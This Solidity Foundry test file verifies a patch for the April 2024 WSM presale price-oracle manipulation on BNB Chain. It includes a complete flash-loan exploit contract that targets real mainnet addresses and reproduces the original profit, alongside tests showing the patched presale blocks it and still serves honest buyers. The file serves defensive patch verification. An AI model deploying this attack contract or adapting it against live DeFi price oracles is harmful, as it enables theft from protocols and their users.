// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the WSM presale (Apr 2024) spot-oracle manipulation.
//
// The fix (patch/fix.diff): PresaleBSCV5.fetchPrice() no longer asks the Uniswap V3
// Quoter for a spot quote on the WSM/WBNB 0.3% pool. It prices WSM from `WSMPrice`, a
// WSM/BNB rate set by the admin or owner (setWSMPriceInBNB), and refuses to sell while no
// rate is set. This is the change the protocol shipped in PresaleBSCV6, minus its
// fallback to the pool quote when the rate is 0.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the implementation behind the presale proxy.
//
// Run: _shared/run_poc.sh 2024-04-WSM_exp --match-path test/WSM_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWBNBLike is IERC20Like {
    function withdraw(uint256) external;
}

interface IUniV3PoolLike {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IUniV3RouterLike {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

interface IQuoterLike {
    function quoteExactOutputSingle(address tokenIn, address tokenOut, uint24 fee, uint256 amountOut, uint160 sqrtPriceLimitX96)
        external
        returns (uint256 amountIn);
}

interface IPresale {
    function buyWithBNB(uint256 amount, bool stake) external payable returns (bool);
    function fetchPrice(uint256 amountOut) external returns (uint256);
    function owner() external view returns (address);
    function paymentWallet() external view returns (address);
    function percent() external view returns (uint256);
    function directTotalTokensSold() external view returns (uint256);
    // added by the patch
    function WSMPrice() external view returns (uint256);
    function setWSMPriceInBNB(uint256 priceInWei) external;
}

IUniV3PoolLike constant BNB_WSM_10000 = IUniV3PoolLike(0x84F3cA9B7a1579fF74059Bd0e8929424D3FA330E);
IUniV3RouterLike constant ROUTER = IUniV3RouterLike(0x74Dca1Bd946b9472B2369E11bC0E5603126E4C18);
IQuoterLike constant QUOTER = IQuoterLike(0xF49D24216Cb5FE7f21b6b47C0F45a4F80d21c7F0);
IERC20Like constant WSM_TOKEN = IERC20Like(0x62694D43Ccb9B64e76e38385d15e325c7712A735);
IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IPresale constant PRESALE = IPresale(0xFB071837728455c581f370704b225ac9eABDfa4a); // proxy
address constant PRESALE_IMPL = 0xC0afd0E40Bb3DCAeBd9451aa5c319B745bF792B4; // PresaleBSCV5 (patched by etch)

/// The DeFiHackLabs attack from test/WSM_exp.sol, moved into its own contract so it can
/// run against both versions (same calls, same amounts, same ignored buyWithBNB result).
contract WSMAttacker {
    constructor() {
        WSM_TOKEN.approve(address(ROUTER), 10_000_000_000_000 ether);
        WBNB.approve(address(ROUTER), 10_000_000_000_000 ether);
    }

    function run() external {
        BNB_WSM_10000.flash(address(this), 5_000_000 ether, 0, "");
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        ROUTER.exactInputSingle(
            IUniV3RouterLike.ExactInputSingleParams({
                tokenIn: address(WSM_TOKEN),
                tokenOut: address(WBNB),
                fee: 3000,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: 5_000_000 ether,
                amountOutMinimum: 1,
                sqrtPriceLimitX96: 0
            })
        );
        WBNB.withdraw(WBNB.balanceOf(address(this)));

        address(PRESALE).call{value: address(this).balance}(
            abi.encodeWithSignature("buyWithBNB(uint256,bool)", 2_770_000, false)
        );

        ROUTER.exactInputSingle{value: address(this).balance}(
            IUniV3RouterLike.ExactInputSingleParams({
                tokenIn: address(WBNB),
                tokenOut: address(WSM_TOKEN),
                fee: 3000,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: address(this).balance,
                amountOutMinimum: 1,
                sqrtPriceLimitX96: 0
            })
        );

        WSM_TOKEN.transfer(address(BNB_WSM_10000), 5_000_000 ether + fee0);
    }

    fallback() external payable {}
}

contract WSMPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc0afd0e40bb3dcaebd9451aa5c319b745bf792b4.hex";
    uint256 constant BUY_AMOUNT = 2_770_000; // whole WSM, as in the PoC

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_569_860);
        vm.label(address(PRESALE), "PresaleProxy");
        vm.label(PRESALE_IMPL, "PresaleBSCV5");
    }

    function _applyPatch() internal {
        vm.etch(PRESALE_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The market rate before any manipulation: the BNB cost per WSM of buying the PoC's
    /// 2,770,000 WSM from the 0.3% pool at the fork block (what an admin would set).
    function _marketPricePerWsm() internal returns (uint256) {
        uint256 cost = QUOTER.quoteExactOutputSingle(address(WBNB), address(WSM_TOKEN), 3000, BUY_AMOUNT * 1e18, 0);
        return (cost * 1e18) / (BUY_AMOUNT * 1e18);
    }

    function _setAdminPrice(uint256 priceInWei) internal {
        vm.prank(PRESALE.owner());
        PRESALE.setWSMPriceInBNB(priceInWei);
    }

    /// Control: on the original code the presale sells 2,770,000 WSM at the crashed price.
    function test_vulnerable_presaleSellsAtCrashedPrice() public {
        uint256 presaleBefore = WSM_TOKEN.balanceOf(address(PRESALE));
        WSMAttacker attacker = new WSMAttacker();
        attacker.run();
        uint256 profit = WSM_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WSM profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: presale WSM lost", presaleBefore - WSM_TOKEN.balanceOf(address(PRESALE)), 18);
        assertEq(profit, 2_517_438_179_912_631_607_253_979, "the PoC's profit");
        assertEq(presaleBefore - WSM_TOKEN.balanceOf(address(PRESALE)), BUY_AMOUNT * 1e18, "presale sold 2.77M WSM");
    }

    /// Same attack, same fork state, patched presale: buyWithBNB no longer reads the pool.
    /// With no admin rate set it refuses to sell ("WSM price not set"); the attacker, left
    /// with only its own dumped-and-rebought WSM, cannot repay the flash loan.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 presaleBefore = WSM_TOKEN.balanceOf(address(PRESALE));
        uint256 soldBefore = PRESALE.directTotalTokensSold();

        vm.expectRevert(bytes("WSM price not set"));
        PRESALE.fetchPrice(BUY_AMOUNT * 1e18);

        WSMAttacker attacker = new WSMAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: presale WSM before", presaleBefore, 18);
        emit log_named_decimal_uint("patched: presale WSM after", WSM_TOKEN.balanceOf(address(PRESALE)), 18);
        assertEq(WSM_TOKEN.balanceOf(address(PRESALE)), presaleBefore, "presale keeps its WSM");
        assertEq(PRESALE.directTotalTokensSold(), soldBefore, "nothing sold");
        assertEq(WSM_TOKEN.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Patched presale with the admin rate set to the pre-attack market price: crashing the
    /// pool no longer changes what the presale charges, so the same attack cannot repay.
    function test_patched_attackFailsAtAdminPrice() public {
        _applyPatch();
        uint256 price = _marketPricePerWsm();
        _setAdminPrice(price);
        emit log_named_decimal_uint("admin WSM price (BNB per WSM)", price, 18);
        emit log_named_decimal_uint("presale charge for 2.77M WSM (BNB)", PRESALE.fetchPrice(BUY_AMOUNT * 1e18), 18);

        uint256 presaleBefore = WSM_TOKEN.balanceOf(address(PRESALE));
        WSMAttacker attacker = new WSMAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();
        assertEq(WSM_TOKEN.balanceOf(address(PRESALE)), presaleBefore, "presale keeps its WSM");
        assertEq(WSM_TOKEN.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// The sale still works for an honest buyer once the admin has set a rate: the buyer pays
    /// amount * rate + `percent` markup, gets the excess back and receives the tokens.
    function test_patched_honestBuyAtAdminPrice() public {
        _applyPatch();
        uint256 price = _marketPricePerWsm();
        _setAdminPrice(price);
        assertEq(PRESALE.WSMPrice(), price);

        uint256 amount = 10_000; // whole WSM
        uint256 base = amount * price; // amount * 1e18 * price / 1e18
        uint256 expectedCost = base + (base * PRESALE.percent()) / 100;
        assertEq(PRESALE.fetchPrice(amount * 1e18), expectedCost, "price = amount * rate + markup");

        address alice = makeAddr("alice");
        vm.deal(alice, expectedCost + 1 ether);
        address wallet = PRESALE.paymentWallet();
        uint256 walletBefore = wallet.balance;

        vm.prank(alice);
        PRESALE.buyWithBNB{value: expectedCost + 1 ether}(amount, false);

        assertEq(WSM_TOKEN.balanceOf(alice), amount * 1e18, "alice receives her WSM");
        assertEq(alice.balance, 1 ether, "excess refunded");
        assertEq(wallet.balance - walletBefore, expectedCost, "payment wallet paid the admin price");
        emit log_named_decimal_uint("honest buy: 10,000 WSM cost (BNB)", expectedCost, 18);
    }

    /// Only the admin or the owner can set the rate.
    function test_patched_onlyAdminOrOwnerSetsPrice() public {
        _applyPatch();
        vm.prank(makeAddr("mallory"));
        vm.expectRevert(bytes("caller not admin or owner"));
        PRESALE.setWSMPriceInBNB(1);
    }
}
